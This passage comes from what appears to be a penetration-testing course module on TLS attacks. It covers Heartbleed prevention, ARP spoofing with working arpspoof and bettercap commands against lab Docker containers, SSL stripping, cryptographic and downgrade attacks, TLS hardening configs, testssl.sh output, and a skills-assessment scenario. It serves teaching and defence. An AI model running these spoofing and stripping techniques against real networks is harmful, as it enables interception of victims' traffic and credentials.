YKxxHU+cgQ6NUBkMqrKlr1yLX4g4niq71Nrev8j+N1yyR0JRJoCGZg==
-----END RSA PRIVATE KEY-----
```

#### Prevention

Preventing the Heartbleed bug is relatively easy, as it is a bug specific to the OpenSSL library. Therefore, it is only necessary to ensure that a web server does not run a vulnerable version of OpenSSL. Vulnerable versions are `OpenSSL 1.0.1 through 1.0.1f`.


# SSL Stripping

Instead of attacking TLS directly, an attacker can also attempt to force a victim to avoid using HTTPS altogether and instead fall back to the unencrypted, insecure HTTP. This can be achieved with an `SSL Stripping` attack (or `HTTP downgrade` attack). To execute such an attack, the attacker must be in a `Man-in-the-Middle (MitM)` position, meaning the attacker can intercept and inject messages between the client and server.

---

## ARP Spoofing

The `Address Resolution Protocol (ARP)` is responsible for resolving physical addresses (such as MAC addresses) from network addresses (such as IP addresses). ARP poisoning or ARP spoofing is an attack that manipulates the normal ARP process to obtain a MitM position.

If two computers in a local network want to communicate, they need to know each other's MAC addresses. While they can obtain their corresponding IP addresses via DNS, ARP is responsible for obtaining the MAC addresses. Let's look at an example to illustrate better how ARP works on a fundamental level:

Let's assume computer A wants to send a packet to computer B, both of which are in the same local network. Computer A knows that computer B has the IP address `192.168.178.2`. To obtain its MAC address, computer A broadcasts an ARP request message in the local network. This request basically corresponds to the question: `Who is 192.168.178.2?`. Since it is a broadcast, all computers on the local network receive this message, including computer B. Computer B then responds with an ARP response message, containing its IP address and MAC address. This corresponds to the message: `I'm 192.168.178.2 and my MAC address is AA:BB:CC:DD:EE:FF`. Computer A can then use the MAC address to transmit the packet to computer B. A will then store the IP and MAC address pair in a local cache to avoid resending the same request if A wants to transmit more data to B.

In ARP spoofing, an attacker sends a forged ARP response message to an ARP request message intended for a different target. By doing so, the attacker impersonates the target. The victim stores the attacker's MAC address in its ARP cache instead of the intended target's MAC address. As a result, the victim transmits all data intended for the target to the attacker, who now occupies a MitM position between the victim and the target. ARP spoofing attacks can be challenging to detect because they do not involve changes to the network infrastructure or devices themselves.

We can run an ARP spoof attack using the `arpspoof` command from the `dsniff` package, which can be installed from the package manager. Afterward, we need to enable IP forwarding:

```shell
sudo apt install dsniff
sysctl -w net.ipv4.ip_forward=1
```

The tool needs to be run as root. We have to specify the network interface and the IP address we want to impersonate. Let's assume we want to fool the Docker container at `172.17.0.4` into thinking that we (running at `172.17.0.1`) are the host `172.17.0.5`. We can spoof the ARP response by running:

```shell
sudo arpspoof -i docker0 -t 172.17.0.4 172.17.0.5   # tell the victim we are the host
sudo arpspoof -i docker0 -t 172.17.0.5 172.17.0.4   # tell the host we are the victim
```

With this command, we periodically broadcast ARP responses saying that we are `172.17.0.5`. If the victim Docker container now attempts to contact the impersonated host at `172.17.0.5`, we have successfully spoofed the ARP request and fooled the victim into thinking we are the host. We can verify this by showing the ARP cache on the victim using the `arp` command:

```shell
arp

Address                  HWtype  HWaddress           Flags Mask            Iface
172.17.0.1               ether   02:42:d4:13:6f:40   C                     eth0
172.17.0.5               ether   02:42:d4:13:6f:40   C                     eth0
```

We can see that the attack was successful because the cached MAC address of `172.17.0.5` is actually our MAC address. In Wireshark, the attack looks like this:

![Network packet capture showing ARP protocol communication. Source addresses query and respond to "Who has 172.17.0.5?" with broadcast messages.](images/module-184-025.png)

Another tool for running an ARP spoofing attack is [bettercap](https://github.com/bettercap/bettercap). We can run it in a Docker container like so:

```shell
docker run -it --privileged --net=host bettercap/bettercap --version

bettercap v2.32.0 (built for linux amd64 with go1.16.4)
```

Let's look at an example similar to the dsniff example above. Since we are going to attack another Docker container, we can drop the `--privileged --net=host` arguments. First, we are going to start an interactive bettercap shell:

```shell
docker run -it  bettercap/bettercap

bettercap v2.32.0 (built for linux amd64 with go1.16.4) [type 'help' for a list of commands]   
172.17.0.0/16 > 172.17.0.2  »
```

Again, our target is running at `172.17.0.4`. Bettercap excludes internal IP addresses by default; therefore, we need to set an additional option. We can do that and start the ARP spoofer like so:

```shell
172.17.0.0/16 > 172.17.0.2  » set arp.spoof.targets 172.17.0.4
172.17.0.0/16 > 172.17.0.2  » set arp.spoof.internal true
172.17.0.0/16 > 172.17.0.2  » arp.spoof on
172.17.0.0/16 > 172.17.0.2  » [13:23:19] [sys.log] [war] arp.spoof arp spoofer started targeting 65534 possible network neighbours of 1 targets.
```

The output indicates that bettercap now spoofs all IP addresses in the target network of `172.17.0.0/16`. A quick look at the traffic in Wireshark confirms this. We can see that bettercap sends spoofed ARP responses to the victim for all IP addresses in the target range. This is done over and over again to find the correct timing to poison the victim's ARP cache:

![Network packet capture showing ARP protocol communication. Source and destination addresses confirm IP addresses like 172.17.0.2 to 172.17.0.9.](images/module-184-026.png)

Lastly, let's examine the impact it has on our victim. Before we started the ARP spoofing attack, our victim's ARP cache looked like this:

```shell
arp

Address                  HWtype  HWaddress           Flags Mask            Iface
172.17.0.1               ether   02:42:0e:65:ef:ce   C                     eth0
```

After starting the attack, it has changed:

```shell
arp

Address                  HWtype  HWaddress           Flags Mask            Iface
172.17.0.1               ether   02:42:ac:11:00:02   C                     eth0
172.17.0.2               ether   02:42:ac:11:00:02   C                     eth0
```

We can see that the MAC address associated with `172.17.0.1` has changed and now points to our attacker's machine at `172.17.0.2`; thus, we have successfully poisoned the victim's ARP cache. Furthermore, after stopping the attack in bettercap with `arp.spoof off`, bettercap automatically restores the victim's poisoned ARP cache to the previous state such that no further clean-up is required:

```shell
arp

Address                  HWtype  HWaddress           Flags Mask            Iface
172.17.0.1               ether   02:42:0e:65:ef:ce   C                     eth0
172.17.0.2               ether   02:42:ac:11:00:02   C                     eth0
```

---

## SSL Stripping Attack

After obtaining a MitM position, an attacker might be able to execute an SSL stripping attack to prevent the victim from establishing a secure TLS connection with the target web server. Instead, the victim is forced to use an insecure HTTP connection that is unencrypted. Since the attacker is in a MitM position, he can read and manipulate all data transmitted by the victim.

However, simply holding a MitM position and forwarding all data between the victim and the web server is not sufficient. Most web servers redirect HTTP requests to HTTPS to ensure that only encrypted communication occurs. In this case, the attacker would be unable to access the encrypted messages once the TLS session is established. We can see an example of such an HTTPS redirect for `hackthebox.com` here:

![HTTP request and response details. Request: GET / HTTP/1.1, host hackthebox.com, user-agent details. Response: HTTP/1.1 301 Moved Permanently, location https://hackthebox.com/, server Cloudflare.](images/module-184-027.png)

In an SSL Stripping attack, the MitM attacker forwards the victim's initial HTTP request to the intended web server. The web server responds with a redirect to HTTPS. Instead of forwarding this response, the attacker establishes the HTTPS connection to the web server himself. After doing so, the attacker accesses the resource the victim requested over his own HTTPS connection and transmits it to the victim over plain HTTP. Thus, there are essentially two separate connections: an HTTP connection from the victim to the attacker, and an HTTPS connection from the attacker to the web server. From the web server's perspective, all requests arrive via a TLS-encrypted tunnel. Thus, the connection is secure. However, the victim communicates with the attacker over unencrypted HTTP, allowing the attacker to access all sensitive information the victim transmits, including potential credentials or payment details.

---

## Prevention

The HTTP Header `Strict-Transport-Security` (HSTS) can be used to prevent SSL Stripping attacks. This header tells the browser that the target site should only be accessed through HTTPS. Any attempt to access the site via HTTP is either rejected by the browser or automatically changed to HTTPS, preventing SSL Stripping attacks on all websites that have been visited at least once in the past.

HSTS does not prevent attacks when visiting a site for the first time. This initial connection can still be sent via insecure HTTP, leaving the door open for an SSL Stripping attack. However, there is an unofficial [HSTS Preload Service](https://hstspreload.org/) operated by Google that many popular web browsers use to connect to a website over HTTPS even when visiting it for the first time.

The HSTS header is set to a value in seconds. This is the time the browser should store that the site can only be accessed via HTTPS. For instance, when accessing `https://www.google.com`, we receive the following response:

```http
HTTP/2 200 OK
Date: Thu, 29 Dec 2022 15:15:38 GMT
Expires: -1
Cache-Control: private, max-age=0
Content-Type: text/html; charset=UTF-8
Strict-Transport-Security: max-age=31536000

<SNIP>
```

We can see the HSTS header in the response. It is set to `31536000` seconds, which is exactly one year. After accessing the website for the first time, all HTTP access is prevented for an entire year.

Additionally, websites can protect subdomains with the `includeSubDomains` directive. This tells the web browser to automatically connect to all subdomains using HTTPS, even if they have not been visited before. An example could look like this:

```http
HTTP/2 200 OK
Date: Thu, 29 Dec 2022 15:15:38 GMT
Expires: -1
Cache-Control: private, max-age=0
Content-Type: text/html; charset=UTF-8
Strict-Transport-Security: max-age=31536000; includeSubDomains

<SNIP>
```


# Cryptographic Attacks

Apart from the padding oracle and compression-based attacks on TLS, some attacks target the cryptographic algorithms directly. For the sake of completeness, let us briefly discuss three such attacks here.

---

## LUCKY13 Attack

The [Lucky13 attack](https://www.ieee-security.org/TC/SP2013/papers/4977a526.pdf) was reported in 2013 and exploits a timing difference in the MAC stage when the CBC mode is used. It is similar to padding oracle attacks. To prevent padding oracle attacks, TLS servers do not leak a verbose error message when the padding is incorrect. Additionally, the server computes a MAC even if the padding was incorrect to avoid detectable timing differences that could enable padding oracle attacks. The Lucky13 attack exploits the fact that this MAC computation also includes the incorrect padding bytes, which can make it slightly slower in some cases. This subtle timing difference can be enough to reveal whether the padding was valid, potentially leading to full plaintext recovery. This attack was patched by most libraries in 2013, but variants have resurfaced repeatedly since. The most important countermeasure against Lucky13 and its variants is to prefer `AEAD` cipher suites over those using `CBC` mode. 

---

## SWEET32 Attack

[Sweet32](https://sweet32.info/) is a `birthday attack` against the block ciphers in TLS. The goal of birthday attacks is to find a collision in block ciphers with short block lengths, such as 64 bit. Older TLS versions use such block ciphers, for instance, `Triple-DES`. To successfully find a collision, an attacker needs to capture hundreds of gigabytes of traffic, which can take multiple days. The TLS connection must remain alive for the duration of the attack. The attack was reported in 2016, and the best countermeasure is to use TLS 1.3, as it eliminates all weak block ciphers with short block lengths.

---

## FREAK Attack

The [Factoring RSA Export Keys (FREAK)](https://freakattack.com/) attack exploits weak encryption that was supported in older TLS versions. SSL 3.0 and TLS 1.0 included `export` cipher suites. These cipher suites are deliberately weak to comply with US export regulations that restricted the export of strong cryptographic software. Since these algorithms were already considered weak in the 1990s, they can be easily broken today due to their short key lengths. FREAK itself is fundamentally a client-side flaw that exposed vulnerable clients to accepting an `EXPORT` cipher suite even though they never offered one. A MitM attacker could manipulate the handshake, tricking the server into believing the client requested an `EXPORT` cipher suite and a vulnerable client would subsequently accept it. Servers vulnerable to the FREAK attack still support `RSA_EXPORT` cipher suites, which are weak by today's standards and can be broken. To prevent exploitation of FREAK, servers must not offer any `EXPORT` cipher suites. Vulnerable clients received patches to FREAK.


# Downgrade Attacks

Instead of targeting the more secure, later versions of TLS, the goal of downgrade attacks is to force a victim to use insecure configurations of TLS. That can either be an older, potentially weaker version of TLS or a flawed cipher suite. After successfully conducting a downgrade attack, an attacker can then focus on breaking the weaker configuration forced upon the client in a second attack step.

More specifically, downgrade vulnerabilities arise when TLS servers support multiple TLS versions, enabling older clients that do not support the latest TLS version to communicate with the server as well. An attacker can potentially exploit this to force even clients that support the latest TLS version to downgrade to an older, less secure TLS version.

---

## Cipher Suite Rollback

Cipher suite rollback attacks target SSL 2.0. That is because the list of cipher suites transmitted by the client and server during the handshake is not integrity-protected with a MAC. It is therefore possible for a MitM attacker to intercept the `ClientHello` message and alter the list of cipher suites in such a way that a weak cipher suite is chosen, for instance by providing only export cipher suites. He can then forward the handshake message along, and the handshake will proceed as usual. The connection established between the client and server will then use a weak cipher suite that the attacker can break.
SSL 3.0 and all TLS versions protect against cipher suite rollback attacks by including the list of cipher suites in the MAC of the handshake's final message, thereby providing integrity protection. That way, changes made by a MitM attacker are detected before the handshake is concluded, leading to an alert and a failed connection establishment.


---

## TLS Downgrade Attacks

The target of TLS downgrade attacks is to force the client to use an older and potentially weaker TLS version for the connection with a server. A MitM attacker can achieve downgrade attacks by continuously interfering in the TLS handshake and dropping packets, resulting in a handshake failure. After a few failed handshake attempts for TLS 1.2, older browsers may fall back to TLS 1.1 for establishing the connection. The attacker can repeat this process until the victim's browser attempts to establish a connection using the desired TLS version.

Exploits for attacks like POODLE and FREAK utilize a downgrade attack as part of their attack chain to target servers running secure TLS versions that still support older, vulnerable TLS versions such as SSL 3.0. To prevent downgrade attacks entirely, support for old TLS versions should be removed completely.


# Testing TLS Configuration

TLS provides confidentiality, integrity, and authenticity if used correctly. When conducting penetration tests on a web server, it is crucial to assess the TLS configuration. If TLS is misconfigured, there is not only a risk to the server but also to all clients establishing TLS sessions with that server. Therefore, a web server should always be configured according to the latest TLS best practices to provide the maximum amount of security for all clients.

---

## Key Management Best Practices

Before jumping into some TLS best practices, let's first discuss some general key management best practices that should be followed whenever cryptographic algorithms are used. We will only discuss this briefly here. For more details, have a look at the [NIST best practices](https://nvlpubs.nist.gov/nistpubs/SpecialPublications/NIST.SP.800-57pt1r5.pdf).

The first thing to keep in mind is that each key should only be used for a single use case, which can either be encryption, signing, authentication, or something else entirely. Using a single key for a single purpose limits the impact of a potential key compromise, as an attacker is limited to the use case for which the key is dedicated.

Additionally, it is important to define `cryptoperiods` after which keys expire and are no longer in use. This limits the exposure of a single key and ensures a limited timeframe for computationally intensive attacks, such as cryptoanalysis or brute-force attacks. After a key is compromised, it should immediately be treated as deprecated and replaced.

There are, of course, a lot more things to keep in mind when it comes to using cryptography correctly. However, these are among the most important ones. Here is a short list of additional things to keep in mind:

- Ensure the existence of complete documentation of the key management processes
- Ensure the key generation process generates strong keys
- Ensure keys are not stored unencrypted
- Ensure that expired, weakened, or compromised keys are replaced and not used anymore
- Ensure that cryptographic keys are stored in a different location than the data it is used on
- Ensure that no hardcoded cryptographic keys are used
- Ensure that no custom cryptographic algorithms are used, but only state-of-the-art and known good algorithms that are considered secure
- Ensure that encryption at rest and encryption in transit are used whenever possible

---

## TLS Versions

Generally, only TLS 1.2 and TLS 1.3 should be offered. TLS 1.0 and 1.1 are considered deprecated and should never be offered. Similarly, SSL 2.0 and SSL 3.0 are completely broken and should not be offered under any circumstances.

We can configure the supported TLS versions in Apache in the `ssl.conf` file:

```bash
SSLProtocol -all +TLSv1.2 +TLSv1.3
```

The same configuration in Nginx's config file looks like this:

```bash
ssl_protocols TLSv1.2 TLSv1.3;
```

---

## Cipher Suites

After the TLS version, the cipher suite is the most essential configuration for the session, as it determines all the cryptographic algorithms used. Therefore, servers ideally should only offer the most secure cipher suites. However, this is infeasible in some scenarios, as not all clients support strong cipher suites. Therefore, weaker cipher suites must be supported to allow legacy clients to use the service. Otherwise, these clients would be locked out from using the service as they are unable to establish a TLS connection with the server. However, these scenarios are rare in practice and supporting weak cipher suites is almost always a misconfiguration.

However, some rules of thumb should be followed when it comes to cipher suites:

- do not offer any `NULL` cipher suites that do not offer encryption
- do not offer any `EXPORT` cipher suites that only offer weak encryption
- preferably use cipher suites that offer PFS. These are all TLS 1.3 cipher suites, and the `ECDHE` and `DHE` cipher suites in TLS 1.2
- preferably use cipher suites in `GCM` mode over cipher suites in `CBC` mode

We can configure the offered cipher suites in Apache to strong cipher suites in the `ssl.conf` file by specifying an explicit list of cipher suites in preferred order:

```bash
# TLS 1.2
SSLCipherSuite ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384:DHE-RSA-CHACHA20-POLY1305

# TLS 1.3
SSLCipherSuite TLSv1.3 TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256
```

The same configuration in Nginx's config file looks like this:

```bash
# TLS 1.2
ssl_ciphers ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES128-GCM-SHA256:DHE-RSA-AES256-GCM-SHA384:DHE-RSA-CHACHA20-POLY1305;

# TLS 1.3
ssl_conf_command Ciphersuites TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256;
```

---

## Best Practices & Tools

To assess the TLS configuration of a web server and determine whether the server is vulnerable to any common TLS vulnerabilities, the tool [testssl.sh](https://github.com/testssl/testssl.sh) can be used. It can be downloaded from GitHub:

```shell
git clone --depth 1 https://github.com/drwetter/testssl.sh.git
cd testssl.sh/
```

We can run all default tests against a server by just specifying the URL:

```shell
bash testssl.sh https://hackthebox.com

<SNIP>

 Testing protocols via sockets except NPN+ALPN 

 SSLv2      not offered (OK)
 SSLv3      not offered (OK)
 TLS 1      offered (deprecated)
 TLS 1.1    offered (deprecated)
 TLS 1.2    offered (OK)
 TLS 1.3    offered (OK): final
 NPN/SPDY   h2, http/1.1 (advertised)
 ALPN/HTTP2 h2, http/1.1 (offered)

 Testing cipher categories 

 NULL ciphers (no encryption)                      not offered (OK)
 Anonymous NULL Ciphers (no authentication)        not offered (OK)
 Export ciphers (w/o ADH+NULL)                     not offered (OK)
 LOW: 64 Bit + DES, RC[2,4], MD5 (w/o export)      not offered (OK)
 Triple DES Ciphers / IDEA                         offered
 Obsoleted CBC ciphers (AES, ARIA etc.)            offered
 Strong encryption (AEAD ciphers) with no FS       offered (OK)
 Forward Secrecy strong encryption (AEAD ciphers)  offered (OK)

<SNIP>

  Server Certificate #1
   Signature Algorithm          SHA256 with RSA
   Server key size              RSA 2048 bits (exponent is 65537)
   Server key usage             Digital Signature, Key Encipherment
   Server extended key usage    TLS Web Server Authentication, TLS Web Client Authentication
   Serial                       041068326595F10235DB8C1A08635245212F (OK: length 18)
   Fingerprints                 SHA1 0405C0130A0579A80F0FAB7E23443A4A0B16129C
                                SHA256 BCE478826AAC55381D60B520FEB1A20B086554B1A50D88CB8DD9F47030737ABE
   Common Name (CN)             *.enterprise.hackthebox.com  (request w/o SNI didn't succeed)
   subjectAltName (SAN)         *.enterprise.hackthebox.com hackthebox.com 
   Trust (hostname)             Ok via SAN (SNI mandatory)
   Chain of trust               Ok   
   EV cert (experimental)       no 
   Certificate Validity (UTC)   86 >= 30 days (2022-12-26 14:27 --> 2023-03-26 14:27)

<SNIP>

 Testing vulnerabilities 

 Heartbleed (CVE-2014-0160)                not vulnerable (OK), no heartbeat extension
 CCS (CVE-2014-0224)                       not vulnerable (OK)
 Ticketbleed (CVE-2016-9244), experiment. not vulnerable (OK), no session tickets
 ROBOT                                     not vulnerable (OK)
 Secure Renegotiation (RFC 5746)           OpenSSL handshake didn't succeed
 Secure Client-Initiated Renegotiation     not vulnerable (OK)
 CRIME, TLS (CVE-2012-4929)                not vulnerable (OK)
 BREACH (CVE-2013-3587)                    no gzip/deflate/compress/br HTTP compression (OK)  - only supplied "/" tested
 POODLE, SSL (CVE-2014-3566)               not vulnerable (OK), no SSLv3 support

<SNIP>

 Rating (experimental) 

 Rating specs (not complete)  SSL Labs's 'SSL Server Rating Guide' (version 2009q from 2020-01-30)
 Specification documentation  https://github.com/ssllabs/research/wiki/SSL-Server-Rating-Guide
 Protocol Support (weighted)  95 (28)
 Key Exchange     (weighted)  90 (27)
 Cipher Strength  (weighted)  90 (36)
 Final Score                  91
 Overall Grade                B
 Grade cap reasons            Grade capped to B. TLS 1.1 offered
                              Grade capped to B. TLS 1.0 offered
                              Grade capped to A. HSTS is not offered
```

From the output, we can see that the tool automatically tests the entire TLS configuration, including cipher suites, offered TLS versions, the certificate, and the existence of common vulnerabilities. Finally, the tool provides a grade and the corresponding reasons for the grading. We can see that the HackTheBox web server still offers TLS 1.0 and TLS 1.1 and does not have the HSTS header configured to prevent SSL Stripping attacks. In a penetration test, we could add these findings to our report as low-risk findings. A lower grade might result in a higher severity rating for misconfigured TLS during a real-life engagement.


# TLS Attacks - Skills Assessment

---

## Scenario

The leading cryptography firm, `CipherForge Labs`, has commissioned an external penetration test of its flagship website after integrating a proprietary encryption suite designed entirely in-house. Confident in the robustness of their custom algorithms, the company has asked you to concentrate specifically on identifying flaws in how the site implements, manages, and relies upon this cryptographic system. The engagement aims to determine whether any design assumptions, integration errors, or misuse of the custom cryptography could expose sensitive client data or undermine the platform's claims of exceptional security. Try to utilize the various techniques you learned in this module to identify and exploit vulnerabilities found in the web application.


